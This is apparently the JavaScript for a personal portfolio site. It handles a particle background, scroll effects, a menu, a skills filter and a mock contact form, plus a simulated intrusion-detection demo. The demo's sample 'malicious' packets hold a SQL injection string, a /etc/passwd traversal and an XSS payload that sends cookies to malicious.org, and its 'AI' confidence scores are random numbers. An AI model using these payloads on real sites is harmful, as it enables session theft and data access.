/* --- NEURAL NET BACKGROUND CANVAS --- */
const canvas = document.getElementById('neural-bg');
const ctx = canvas.getContext('2d');

let particlesArray = [];
const maxDistance = 100; // max distance to draw a line between dots

// Particle constructor
class Particle {
    constructor(x, y, directionX, directionY, size, color) {
        this.x = x;
        this.y = y;
        this.directionX = directionX;
        this.directionY = directionY;
        this.size = size;
        this.color = color;
    }
    // Draw single particle
    draw() {
        ctx.beginPath();
        ctx.arc(this.x, this.y, this.size, 0, Math.PI * 2, false);
        ctx.fillStyle = this.color;
        ctx.fill();
    }
    // Update movement and boundaries
    update() {
        if (this.x > canvas.width || this.x < 0) {
            this.directionX = -this.directionX;
        }
        if (this.y > canvas.height || this.y < 0) {
            this.directionY = -this.directionY;
        }
        this.x += this.directionX;
        this.y += this.directionY;
        this.draw();
    }
}

// Populate particles array
function initParticles() {
    particlesArray = [];
    let numberOfParticles = (canvas.width * canvas.height) / 25000;
    numberOfParticles = Math.min(numberOfParticles, 60); // Cap particles for performance
    
    for (let i = 0; i < numberOfParticles; i++) {
        let size = Math.random() * 2 + 1;
        let x = Math.random() * (canvas.width - size * 2) + size;
        let y = Math.random() * (canvas.height - size * 2) + size;
        let directionX = (Math.random() * 0.8) - 0.4; // Faster drift speed
        let directionY = (Math.random() * 0.8) - 0.4;
        
        // Use neon cyan or neon purple colors
        let color = Math.random() > 0.5 ? 'rgba(0, 242, 254, 0.15)' : 'rgba(155, 81, 224, 0.15)';
        
        particlesArray.push(new Particle(x, y, directionX, directionY, size, color));
    }
}

// Connect points that are close
function connectParticles() {
    const limit = (canvas.width / 12) * (canvas.height / 12);
    for (let a = 0; a < particlesArray.length; a++) {
        const pA = particlesArray[a];
        for (let b = a + 1; b < particlesArray.length; b++) {
            const pB = particlesArray[b];
            const dx = pA.x - pB.x;
            const dy = pA.y - pB.y;
            // Quick bounding box check to bypass costly square multiplications
            if (Math.abs(dx) < 90 && Math.abs(dy) < 90) {
                const distance = dx * dx + dy * dy;
                if (distance < limit) {
                    let opacityValue = 1 - (distance / 15000);
                    opacityValue = Math.max(0, Math.min(opacityValue, 0.1));
                    ctx.strokeStyle = `rgba(0, 242, 254, ${opacityValue})`;
                    ctx.lineWidth = 1;
                    ctx.beginPath();
                    ctx.moveTo(pA.x, pA.y);
                    ctx.lineTo(pB.x, pB.y);
                    ctx.stroke();
                }
            }
        }
    }
}

// Animation loop
function animateParticles() {
    ctx.clearRect(0, 0, canvas.width, canvas.height);
    for (let i = 0; i < particlesArray.length; i++) {
        particlesArray[i].update();
    }
    connectParticles();
    requestAnimationFrame(animateParticles);
}

// Canvas sizing
function resizeCanvas() {
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
    initParticles();
}

// Initialize canvas listeners
window.addEventListener('resize', resizeCanvas);
resizeCanvas();
animateParticles();


/* --- SCROLL REVEAL OBSERVER --- */
const revealElements = document.querySelectorAll('.reveal');
const revealObserver = new IntersectionObserver((entries, observer) => {
    entries.forEach(entry => {
        if (entry.isIntersecting) {
            entry.target.classList.add('active');
            observer.unobserve(entry.target); // Trigger once
        }
    });
}, {
    threshold: 0.1,
    rootMargin: '0px 0px -50px 0px'
});

revealElements.forEach(el => {
    revealObserver.observe(el);
});


/* --- MOBILE HAMBURGER MENU --- */
const menuToggle = document.getElementById('menu-toggle');
const navMenu = document.getElementById('nav-menu');
const navLinks = document.querySelectorAll('.nav-link');

if (menuToggle && navMenu) {
    menuToggle.addEventListener('click', () => {
        menuToggle.classList.toggle('active');
        navMenu.classList.toggle('active');
    });

    // Close menu when clicking nav link
    navLinks.forEach(link => {
        link.addEventListener('click', () => {
            menuToggle.classList.remove('active');
            navMenu.classList.remove('active');
        });
    });
}


/* --- SKILLS FILTER CATEGORIES --- */
const filterButtons = document.querySelectorAll('.filter-btn');
const skillCards = document.querySelectorAll('.skill-card');

filterButtons.forEach(button => {
    button.addEventListener('click', () => {
        // Toggle Active Class on buttons
        filterButtons.forEach(btn => btn.classList.remove('active'));
        button.classList.add('active');
        
        const filterCategory = button.getAttribute('data-filter');
        
        skillCards.forEach(card => {
            const cardCategory = card.getAttribute('data-category');
            if (filterCategory === 'all' || cardCategory === filterCategory) {
                card.classList.remove('hidden');
                card.style.opacity = '0';
                setTimeout(() => {
                    card.style.opacity = '1';
                }, 50);
            } else {
                card.classList.add('hidden');
            }
        });
    });
});


/* --- SENTINELNET NIDS LIVE INTERACTIVE SIMULATOR --- */
const simConsole = document.getElementById('sim-console');
const evalVerdict = document.getElementById('eval-verdict');
const evalBar = document.getElementById('eval-bar');
const evalTime = document.getElementById('eval-time');
const evalConfidence = document.getElementById('eval-confidence');
const simIndicator = document.getElementById('sim-indicator');

let simIsProcessing = false;

// Safe requests definitions
const safePackets = [
    { source: "192.168.1.108", endpoint: "GET /index.html", size: "1.2 KB", method: "HTTP/1.1", agent: "Mozilla/5.0 Chrome/120.0" },
    { source: "192.168.1.115", endpoint: "GET /static/css/style.css", size: "14.8 KB", method: "HTTP/1.1", agent: "Mozilla/5.0 Safari/605" },
    { source: "192.168.1.40", endpoint: "POST /api/v1/auth/session-renew", size: "256 B", method: "HTTPS", agent: "MobileAppClient/2.4" },
    { source: "192.168.1.92", endpoint: "GET /images/logo.png", size: "48.2 KB", method: "HTTP/2", agent: "Mozilla/5.0 Firefox/115" }
];

// Exploit requests definitions
const maliciousPackets = [
    { type: "DDoS Attack Vector (SYN Flood)", source: "172.56.12.195", endpoint: "SYN FLOOD packet stream", rate: "12,400 req/sec", method: "TCP Raw", flags: "SYN-ONLY" },
    { type: "SQL Injection Exploit", source: "84.120.45.9", endpoint: "POST /api/v1/users/login", payload: "admin' UNION SELECT username, password FROM users --", method: "HTTPS" },
    { type: "Directory Traversal Scan", source: "195.12.44.82", endpoint: "GET /etc/passwd", payload: "../../etc/passwd", method: "HTTP/1.1" },
    { type: "Cross-Site Scripting (XSS)", source: "210.15.82.11", endpoint: "POST /comments/new", payload: "<script>fetch('http://malicious.org/steal?c='+document.cookie)</script>", method: "HTTPS" }
];

function logToConsole(text, styleClass = '') {
    const line = document.createElement('div');
    line.className = `console-line ${styleClass}`;
    line.textContent = `> ${text}`;
    simConsole.appendChild(line);
    simConsole.scrollTop = simConsole.scrollHeight; // Auto-scroll
}

function sendSimPacket(type) {
    if (simIsProcessing) return;
    simIsProcessing = true;
    
    // Clear old status
    evalVerdict.className = "eval-verdict scanning";
    evalVerdict.textContent = "ANALYZING...";
    evalBar.className = "eval-bar-inner";
    evalBar.style.width = "40%";
    evalTime.textContent = "...";
    evalConfidence.textContent = "...";
    simIndicator.textContent = "INSPECTING";
    simIndicator.style.color = "var(--warning)";
    simIndicator.style.borderColor = "rgba(255, 234, 0, 0.3)";
    simIndicator.style.background = "rgba(255, 234, 0, 0.08)";
    
    if (type === 'normal') {
        const idx = Math.floor(Math.random() * safePackets.length);
        const p = safePackets[idx];
        
        logToConsole(`[INCOMING] Request from ${p.source} -> ${p.endpoint}`, 'text-cyan');
        
        setTimeout(() => {
            logToConsole(`[DECODER] Protocol: ${p.method} | Size: ${p.size} | User-Agent: ${p.agent.substring(0,25)}...`, 'text-dim');
            evalBar.style.width = "75%";
        }, 150);

        setTimeout(() => {
            logToConsole(`[NIDS-ENGINE] Running AI intrusion vector validation...`, 'text-dim');
            evalBar.style.width = "100%";
        }, 350);

        setTimeout(() => {
            logToConsole(`[DECISION] Model outcome: SAFE. Request permitted.`, 'text-green');
            
            // UI adjustments
            evalVerdict.className = "eval-verdict normal";
            evalVerdict.textContent = "NORMAL";
            evalBar.classList.add('success');
            
            const randConf = (97.5 + Math.random() * 2.3).toFixed(2);
            const randTime = (0.8 + Math.random() * 0.9).toFixed(2);
            evalConfidence.textContent = `${randConf}%`;
            evalTime.textContent = `${randTime} ms`;
            
            simIndicator.textContent = "ONLINE";
            simIndicator.style.color = "var(--success)";
            simIndicator.style.borderColor = "rgba(0, 230, 118, 0.3)";
            simIndicator.style.background = "rgba(0, 230, 118, 0.08)";
            simIsProcessing = false;
        }, 600);
        
    } else {
        const idx = Math.floor(Math.random() * maliciousPackets.length);
        const p = maliciousPackets[idx];
        
        logToConsole(`[ALERT] Ingress stream detected from ${p.source}`, 'text-warning');
        
        setTimeout(() => {
            if (p.rate) {
                logToConsole(`[DECODER] Protocol: ${p.method} | Rate: ${p.rate} | Target: ${p.flags || p.endpoint}`, 'text-warning');
            } else {
                logToConsole(`[DECODER] Payload contains raw query signatures. Length: ${p.payload.length} chars.`, 'text-warning');
            }
            evalBar.style.width = "70%";
        }, 150);

        setTimeout(() => {
            logToConsole(`[NIDS-ENGINE] AI Classification triggered... anomaly threshold breached!`, 'text-red');
            evalBar.style.width = "100%";
        }, 350);

        setTimeout(() => {
            logToConsole(`[BLOCK] INTRUSION BLOCKED: ${p.type} detected. IP quarantined.`, 'text-red');
            
            // UI adjustments
            evalVerdict.className = "eval-verdict suspicious";
            evalVerdict.textContent = "SUSPICIOUS";
            evalBar.classList.add('danger');
            
            const randConf = (99.1 + Math.random() * 0.8).toFixed(2);
            const randTime = (0.4 + Math.random() * 0.5).toFixed(2);
            evalConfidence.textContent = `${randConf}%`;
            evalTime.textContent = `${randTime} ms`;
            
            simIndicator.textContent = "THREAT BLOCKED";
            simIndicator.style.color = "var(--danger)";
            simIndicator.style.borderColor = "rgba(255, 23, 68, 0.3)";
            simIndicator.style.background = "rgba(255, 23, 68, 0.08)";
            simIsProcessing = false;
        }, 600);
    }
}


/* --- CONTACT FORM MOCK HANDLING --- */
function handleFormSubmit(event) {
    event.preventDefault();
    
    const form = event.target;
    const btnSubmit = document.getElementById('btn-submit');
    const statusDiv = document.getElementById('form-status');
    
    // Save original button content
    const originalBtnHTML = btnSubmit.innerHTML;
    
    // Set UI loading state
    btnSubmit.disabled = true;
    btnSubmit.textContent = "Sending message...";
    statusDiv.className = "form-status";
    statusDiv.textContent = "";
    
    // Simulate sending message API
    setTimeout(() => {
        btnSubmit.disabled = false;
        btnSubmit.innerHTML = originalBtnHTML;
        
        // Show status success
        statusDiv.className = "form-status success";
        statusDiv.textContent = "Message sent successfully! Nakka will get back to you shortly.";
        
        // Reset form inputs
        form.reset();
        
        // Clear message after 5 seconds
        setTimeout(() => {
            statusDiv.textContent = "";
            statusDiv.className = "form-status";
        }, 5000);
    }, 1500);
}
